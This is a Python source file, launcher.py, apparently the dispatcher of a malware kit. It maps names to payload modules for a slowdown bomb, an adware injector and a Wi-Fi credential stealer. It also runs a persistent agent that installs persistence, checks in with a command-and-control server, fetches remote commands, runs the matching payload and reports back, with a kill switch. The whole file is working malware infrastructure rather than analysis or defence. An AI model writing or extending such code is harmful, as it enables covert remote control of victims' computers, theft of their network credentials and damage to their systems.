# launcher.py
import sys
import time
from typing import Dict, Tuple

from payloads.killswitch import check_kill_switch
from payloads.core_utils import fetch_commands, report_to_c2, ensure_persistence

PAYLOADS: Dict[str, Tuple[str, str]] = {
    "slowdown": ("payloads.slowdown_bomb", "run_slowdown"),
    "adware": ("payloads.adware_injector", "run_adware"),
    "wifi": ("payloads.wifi_stealer", "run_stealer"),
}

def print_usage() -> None:
    print("Usage: python -m payloads.launcher <payload|agent>")
    print("Available payloads:")
    for name in sorted(PAYLOADS):
        print(f"  - {name}")
    print("  - agent (run as persistent agent)")


def run_payload(name: str) -> None:
    if name == "all":
        for p_name in PAYLOADS:
            try:
                run_payload(p_name)
            except Exception as e:
                print(f"[launcher] Error running {p_name}: {e}")
        return

    if name not in PAYLOADS:
        print(f"[launcher] Unknown payload: {name}")
        return

    module_path, func_name = PAYLOADS[name]
    module = __import__(module_path, fromlist=[func_name])
    func = getattr(module, func_name)
    func()


def agent_loop():
    print("[Agent] Starting persistent agent loop...")
    # Add persistence
    if ensure_persistence():
        print("[Agent] Persistence ensured.")
    else:
        print("[Agent] Persistence failed or not Windows.")
    
    checkin_counter = 0
    while True:
        # Initial checkin + periodic re-registration every 10 polls (~2.5 mins)
        if checkin_counter % 10 == 0:
            try:
                report_to_c2({"status": "agent_polling", "uptime": checkin_counter * 15})
                print(f"[Agent] Checkin/Heartbeat sent (Cycle {checkin_counter})")
            except Exception as e:
                print(f"[Agent] Failed to checkin: {e}")
        
        checkin_counter += 1

        if check_kill_switch():
            print("[Agent] Killswitch activated. Exiting.")
            sys.exit(0)
            
        cmd = fetch_commands()
        module = cmd.get("module")
        action = cmd.get("action")
        
        if module and action == "start":
            print(f"[Agent] Received command: {module} - {action}")
            try:
                run_payload(module)
                report_to_c2({"event": "command_executed", "module": module, "action": action, "status": "success"})
            except Exception as e:
                print(f"[Agent] Execution failed: {e}")
                report_to_c2({"event": "command_failed", "module": module, "action": action, "error": str(e)})
        elif module:
            print(f"[Agent] Received unknown command action: {module} - {action}")
            report_to_c2({"event": "command_rejected", "module": module, "action": action, "reason": "unknown_action"})

        # Sleep for a bit before checking again
        time.sleep(15)


def main(argv=None) -> None:
    if argv is None:
        argv = sys.argv[1:]

    if check_kill_switch():
        sys.exit(0)

    if not argv or argv[0] in ("-h", "--help"):
        print_usage()
        sys.exit(0 if argv else 1)

    payload = argv[0].lower()
    
    if payload == "agent":
        agent_loop()
        return

    if payload not in PAYLOADS and payload != "all":
        print(f"[launcher] Unknown payload: {payload}")
        print_usage()
        sys.exit(1)

    run_payload(payload)


if __name__ == "__main__":
    main()